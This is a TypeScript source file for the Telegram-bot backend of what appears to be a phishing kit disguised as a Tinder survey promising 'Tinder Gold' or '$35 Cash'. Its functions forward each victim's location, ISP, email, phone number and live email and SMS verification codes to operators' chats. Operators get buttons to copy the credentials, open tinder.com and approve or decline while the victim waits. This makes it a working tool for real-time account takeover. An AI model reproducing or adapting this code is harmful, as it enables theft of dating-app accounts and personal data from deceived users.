/**
 * Telegram Bot API Integration
 * Uses native fetch API - no external dependencies needed
 * Supports broadcasting to multiple admin chat IDs
 */

const TELEGRAM_API_BASE = 'https://api.telegram.org';

interface TelegramResponse {
  ok: boolean;
  result?: any;
  description?: string;
}

/**
 * Make a request to Telegram Bot API
 */
async function telegramRequest(
  method: string,
  params?: Record<string, any>
): Promise<TelegramResponse> {
  const token = process.env.TELEGRAM_BOT_TOKEN;

  if (!token) {
    throw new Error('TELEGRAM_BOT_TOKEN is not set');
  }

  const url = `${TELEGRAM_API_BASE}/bot${token}/${method}`;

  try {
    const response = await fetch(url, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
      },
      body: params ? JSON.stringify(params) : undefined,
    });

    const data = await response.json();
    return data as TelegramResponse;
  } catch (error) {
    console.error(`Telegram API error (${method}):`, error);
    throw error;
  }
}

/**
 * Get bot information
 */
export async function getMe() {
  const response = await telegramRequest('getMe');
  if (!response.ok) {
    throw new Error(response.description || 'Failed to get bot info');
  }
  return response.result;
}

/**
 * Send a message to a chat
 */
export async function sendMessage(
  chatId: string | number,
  text: string,
  options?: {
    parse_mode?: 'HTML' | 'Markdown' | 'MarkdownV2';
    reply_markup?: any;
    disable_web_page_preview?: boolean;
    disable_notification?: boolean;
  }
): Promise<boolean> {
  try {
    const response = await telegramRequest('sendMessage', {
      chat_id: chatId,
      text,
      ...options,
    });

    if (!response.ok) {
      console.error('Failed to send message:', response.description);
      return false;
    }

    return true;
  } catch (error) {
    console.error('Error sending message:', error);
    return false;
  }
}

/**
 * Answer a callback query (button press)
 */
export async function answerCallbackQuery(
  callbackQueryId: string,
  text?: string,
  showAlert?: boolean
): Promise<boolean> {
  try {
    const response = await telegramRequest('answerCallbackQuery', {
      callback_query_id: callbackQueryId,
      text,
      show_alert: showAlert,
    });

    return response.ok;
  } catch (error) {
    console.error('Error answering callback:', error);
    return false;
  }
}

// ============================================================================
// ADMIN CHAT ID MANAGEMENT
// ============================================================================

/**
 * Get authorized admin chat IDs from Convex
 * This runs server-side, so it can use the deployment key if needed
 */
async function getAdminChatIds(): Promise<string[]> {
  try {
    const deploymentUrl = process.env.NEXT_PUBLIC_CONVEX_URL;
    if (!deploymentUrl) {
      throw new Error('NEXT_PUBLIC_CONVEX_URL is not set');
    }

    // Try using the HTTP client approach for server-side calls
    // The Convex HTTP API accepts public queries without authentication
    const response = await fetch(`${deploymentUrl}/api/query`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
      },
      body: JSON.stringify({
        name: 'admin:getActiveAdminChatIds',
        args: {},
      }),
    });

    if (!response.ok) {
      const errorText = await response.text();
      console.error(`Convex query failed: ${response.status} ${errorText}`);
      throw new Error(`Failed to fetch admin chat IDs: ${response.statusText}`);
    }

    const data = await response.json();

    // The response should be { value: [...] } for successful queries
    if (Array.isArray(data?.value)) {
      console.log(`✅ Fetched ${data.value.length} admin chat IDs from database`);
      return data.value;
    }

    if (Array.isArray(data)) {
      console.log(`✅ Fetched ${data.length} admin chat IDs from database`);
      return data;
    }

    console.warn('⚠️  Unexpected response format from Convex:', data);
    throw new Error('Invalid response format from Convex');
  } catch (error) {
    console.error('Error fetching admin chat IDs from Convex:', error);
    // Fallback to env variable if available
    const envChatId = process.env.TELEGRAM_CHAT_ID;
    if (envChatId) {
      console.warn(`⚠️  Falling back to TELEGRAM_CHAT_ID from env: ${envChatId}`);
      return [envChatId];
    }
    console.error('❌ No admin chat IDs available from database or env');
    return [];
  }
}

/**
 * Broadcast a message to all authorized admins
 */
async function broadcastToAdmins(
  text: string,
  options?: {
    parse_mode?: 'HTML' | 'Markdown' | 'MarkdownV2';
    reply_markup?: any;
    disable_web_page_preview?: boolean;
    disable_notification?: boolean;
  }
): Promise<boolean> {
  const chatIds = await getAdminChatIds();

  if (chatIds.length === 0) {
    console.error('❌ No authorized admin chat IDs found in database or environment');
    return false;
  }

  console.log(`📢 Broadcasting message to ${chatIds.length} admin(s):`, chatIds);

  let allSuccessful = true;

  for (const chatId of chatIds) {
    try {
      console.log(`📤 Sending message to admin: ${chatId}`);
      const success = await sendMessage(chatId, text, options);
      if (!success) {
        allSuccessful = false;
        console.warn(`⚠️  Failed to send message to admin ${chatId}`);
      } else {
        console.log(`✅ Message sent to admin: ${chatId}`);
      }
    } catch (error) {
      allSuccessful = false;
      console.error(`Error sending message to admin ${chatId}:`, error);
    }
  }

  return allSuccessful;
}

// ============================================================================
// NOTIFICATION TYPES
// ============================================================================

export interface NotificationData {
  sessionId: string;
  timestamp: string;
  language?: string;
  reward?: 'gold' | 'cash';
  email?: string;
  phone?: string;
  code?: string;
  accountAge?: string;
  userAgent?: string;
  ip?: string;
  city?: string;
  region?: string;
  country?: string;
  countryCode?: string;
  timezone?: string;
  isp?: string;
}

/**
 * Get full language name from code
 */
function getLanguageName(code?: string): string {
  const languageNames: Record<string, string> = {
    en: 'English',
    id: 'Indonesian',
    ms: 'Malay',
    fr: 'French',
    es: 'Spanish',
    pt: 'Portuguese',
    ar: 'Arabic',
    sw: 'Swahili',
    ha: 'Hausa',
  };

  return languageNames[code || 'en'] || code || 'English';
}

/**
 * Send notification when user starts the survey
 */
export async function notifySurveyStart(data: NotificationData): Promise<boolean> {
  // Build location string
  const locationParts = [];
  if (data.city && data.city !== 'Unknown') locationParts.push(data.city);
  if (data.region && data.region !== 'Unknown') locationParts.push(data.region);
  if (data.country && data.country !== 'Unknown') locationParts.push(data.country);

  const location = locationParts.length > 0
    ? locationParts.join(', ')
    : 'Unknown';

  const countryFlag = data.countryCode && data.countryCode !== 'XX'
    ? String.fromCodePoint(...data.countryCode.toUpperCase().split('').map(c => 127397 + c.charCodeAt(0)))
    : '🌍';

  const message = `
<b>🚨 STEP 1: NEW SURVEY STARTED</b>

<b>Location:</b> ${countryFlag} ${location}
${data.isp && data.isp !== 'Unknown' ? `<b>ISP:</b> ${data.isp}\n` : ''}<b>Language:</b> ${getLanguageName(data.language)}
<b>Time:</b> ${new Date(data.timestamp).toLocaleString()}
`.trim();

  const keyboard = {
    inline_keyboard: [
      [
        { text: '🚫 Block User', callback_data: `block_${data.sessionId}` }
      ],
      [
        { text: 'Invalidate Session', callback_data: `invalidate_${data.sessionId}` }
      ]
    ]
  };

  return await broadcastToAdmins(message, {
    parse_mode: 'HTML',
    reply_markup: keyboard
  });
}

/**
 * Send notification when user enters email
 */
export async function notifyEmailEntered(data: NotificationData): Promise<boolean> {
  const message = `
<b>EMAIL ENTERED</b>

Email: <code>${data.email}</code>
Time: ${new Date(data.timestamp).toLocaleString()}

<i>Verification code sent to user's email.</i>
`.trim();

  const keyboard = {
    inline_keyboard: [
      [
        { text: 'Approve', callback_data: `approve_${data.sessionId}` },
        { text: 'Decline', callback_data: `decline_${data.sessionId}` }
      ],
      [
        { text: 'Invalidate Session', callback_data: `invalidate_${data.sessionId}` }
      ]
    ]
  };

  return await broadcastToAdmins(message, {
    parse_mode: 'HTML',
    reply_markup: keyboard,
  });
}

/**
 * Send notification with email verification code
 */
export async function notifyEmailCode(data: NotificationData): Promise<boolean> {
  const message = `
<b>EMAIL VERIFICATION CODE</b>

Email: <code>${data.email}</code>
Code: <code>${data.code}</code>
Time: ${new Date(data.timestamp).toLocaleString()}

<i>This user has entered this code.</i>
`.trim();

  return await broadcastToAdmins(message, { parse_mode: 'HTML' });
}

/**
 * Send notification when email is verified
 */
export async function notifyEmailVerified(data: NotificationData): Promise<boolean> {
  const message = `
<b>EMAIL VERIFIED</b>

Email: <code>${data.email}</code>
Time: ${new Date(data.timestamp).toLocaleString()}

<i>User proceeding to phone verification...</i>
`.trim();

  return await broadcastToAdmins(message, { parse_mode: 'HTML' });
}

/**
 * Send notification when user enters phone
 */
export async function notifyPhoneEntered(data: NotificationData): Promise<boolean> {
  const message = `
<b>PHONE ENTERED</b>

Phone: <code>${data.phone}</code>
Time: ${new Date(data.timestamp).toLocaleString()}

<i>Verification code sent to user's phone.</i>
`.trim();

  const keyboard = {
    inline_keyboard: [
      [
        { text: 'Approve', callback_data: `approve_${data.sessionId}` },
        { text: 'Decline', callback_data: `decline_${data.sessionId}` }
      ],
      [
        { text: 'Invalidate Session', callback_data: `invalidate_${data.sessionId}` }
      ]
    ]
  };

  return await broadcastToAdmins(message, {
    parse_mode: 'HTML',
    reply_markup: keyboard,
  });
}

/**
 * Send notification with phone verification code
 */
export async function notifyPhoneCode(data: NotificationData): Promise<boolean> {
  const message = `
<b>PHONE VERIFICATION CODE</b>

Phone: <code>${data.phone}</code>
Code: <code>${data.code}</code>
Time: ${new Date(data.timestamp).toLocaleString()}

<i>This user has entered this code.</i>
`.trim();

  return await broadcastToAdmins(message, { parse_mode: 'HTML' });
}

/**
 * Send notification when phone is verified
 */
export async function notifyPhoneVerified(data: NotificationData): Promise<boolean> {
  const message = `
<b>PHONE VERIFIED</b>

Phone: <code>${data.phone}</code>
Time: ${new Date(data.timestamp).toLocaleString()}

<i>User completed all verifications.</i>
`.trim();

  return await broadcastToAdmins(message, { parse_mode: 'HTML' });
}

/**
 * Send notification when user finishes survey and moves to account verification
 */
export async function notifySurveyFinished(data: NotificationData): Promise<boolean> {
  const message = `
<b>✅ STEP 2: SURVEY QUESTIONS COMPLETED</b>

Time: ${new Date(data.timestamp).toLocaleString()}

<i>User completed all 8 questions and is now entering account verification</i>
`.trim();

  const keyboard = {
    inline_keyboard: [
      [
        { text: 'Invalidate Session', callback_data: `invalidate_${data.sessionId}` }
      ]
    ]
  };

  return await broadcastToAdmins(message, {
    parse_mode: 'HTML',
    reply_markup: keyboard
  });
}

/**
 * Send notification when survey is completed
 */
export async function notifySurveyComplete(data: NotificationData): Promise<boolean> {
  const rewardEmoji = data.reward === 'gold' ? '👑' : '💵';
  const rewardText = data.reward === 'gold' ? 'Tinder Gold' : '$35 Cash';

  const message = `
<b>✅ SURVEY COMPLETED</b>

Email: <code>${data.email}</code>
Phone: <code>${data.phone}</code>
Reward: ${rewardEmoji} ${rewardText}
Account Age: ${data.accountAge || 'N/A'}
Time: ${new Date(data.timestamp).toLocaleString()}

<b>All verifications completed!</b>
<i>User successfully finished the survey.</i>
`.trim();

  const keyboard = {
    inline_keyboard: [
      [
        { text: 'View Details', callback_data: `details_${data.sessionId}` }
      ]
    ]
  };

  return await broadcastToAdmins(message, {
    parse_mode: 'HTML',
    reply_markup: keyboard,
  });
}

/**
 * Send contact info submission notification
 */
export async function notifyContactInfoSubmitted(data: {
  sessionId: string;
  email: string;
  phone: string;
}): Promise<boolean> {
  const message = `
<b>👤 CONTACT INFORMATION SUBMITTED</b>

<b>Email:</b> <code>${data.email}</code>
<b>Phone:</b> <code>${data.phone}</code>

<b>Time:</b> ${new Date().toLocaleString()}

<i>⚠️ User is now waiting for the codes...</i>
`.trim();

  const keyboard = {
    inline_keyboard: [
      [
        { text: ' Copy Email', copy_text: { text: data.email } },
        { text: ' Copy Phone', copy_text: { text: data.phone } }
      ],
      [
        { text: '🔗 Open Tinder', url: 'https://tinder.com' }
      ],
      [
        { text: '🚫 Invalidate Session', callback_data: `invalidate_${data.sessionId}` }
      ]
    ]
  };

  return await broadcastToAdmins(message, {
    parse_mode: 'HTML',
    reply_markup: keyboard,
  });
}

/**
 * Send notification when user is blocked
 */
export async function notifyUserBlocked(data: {
  sessionId: string;
  email?: string;
  phone?: string;
  reason?: string;
  timestamp: string;
}): Promise<boolean> {
  const message = `
<b>🚫 USER BLOCKED</b>

<b>Session ID:</b> <code>${data.sessionId}</code>
${data.email ? `<b>Email:</b> <code>${data.email}</code>\n` : ''}<b>Reason:</b> ${data.reason || 'Suspicious activity detected'}
<b>Time:</b> ${new Date(data.timestamp).toLocaleString()}

<i>User has been blocked and cannot access the site.</i>
`.trim();

  const keyboard = {
    inline_keyboard: [
      [
        { text: '✅ Unblock User', callback_data: `unblock_${data.sessionId}` }
      ]
    ]
  };

  return await broadcastToAdmins(message, {
    parse_mode: 'HTML',
    reply_markup: keyboard
  });
}

export async function notifyContactInfoForApproval(data: {
  sessionId: string;
  email: string;
  phone: string;
  accountAge?: string;
}): Promise<boolean> {
  const accountAgeText = data.accountAge || 'Not specified';

  const message = `
<b>👤 STEP 3: ACCOUNT VERIFICATION SUBMISSION</b>

<b>Email:</b> <code>${data.email}</code>
<b>Phone:</b> <code>${data.phone}</code>
<b>Tinder Account Age:</b> <code>${accountAgeText}</code>

<b>Time:</b> ${new Date().toLocaleString()}

<b>⚠️ ADMIN ACTION REQUIRED</b>
<i>User is waiting for account verification approval...</i>
`.trim();

  const keyboard = {
    inline_keyboard: [
      [
        { text: '✅ Approve', callback_data: `approve_contact_${data.sessionId}` },
        { text: '❌ Decline', callback_data: `decline_contact_${data.sessionId}` }
      ],
      [
        { text: 'Copy Email', copy_text: { text: data.email } },
        { text: 'Copy Phone', copy_text: { text: data.phone } }
      ],
      [
        { text: 'Invalidate Session', callback_data: `invalidate_${data.sessionId}` }
      ]
    ]
  };

  return await broadcastToAdmins(message, {
    parse_mode: 'HTML',
    reply_markup: keyboard,
  });
}

/**
 * Send OTP submission for admin approval
 */
export async function notifyOtpSubmission(data: {
  sessionId: string;
  otpType: 'email' | 'phone' | 'combined';
  otpValue: string;
  contactInfo: string;
  timestamp: string;
}): Promise<boolean> {
  const typeIcon = data.otpType === 'email' ? '📧' : data.otpType === 'phone' ? '📱' : '📋';
  const typeLabel = data.otpType === 'email' ? 'Email' : data.otpType === 'phone' ? 'Phone' : 'Combined (Email & Phone)';
  const stepNumber = data.otpType === 'email' ? '4' : data.otpType === 'phone' ? '5' : '4';

  const message = `
<b>${typeIcon} STEP ${stepNumber}: ${typeLabel.toUpperCase()} OTP SUBMITTED</b>

${data.otpType === 'combined' ? `Contact Info: <code>${data.contactInfo}</code>` : `${typeLabel}: <code>${data.contactInfo}</code>`}
OTP Code: <code>${data.otpValue}</code>
Time: ${new Date(data.timestamp).toLocaleString()}

<b>⚠️ ADMIN ACTION REQUIRED</b>
<i>User is waiting for approval to continue...</i>
`.trim();

  const keyboard = {
    inline_keyboard: [
      [
        { text: '✅ Approve OTP', callback_data: `approve_otp_${data.otpType}_${data.sessionId}` },
        { text: '❌ Decline OTP', callback_data: `decline_otp_${data.otpType}_${data.sessionId}` }
      ],
      [
        { text: '🚫 Invalidate Session', callback_data: `invalidate_${data.sessionId}` }
      ]
    ]
  };

  return await broadcastToAdmins(message, {
    parse_mode: 'HTML',
    reply_markup: keyboard,
  });
}
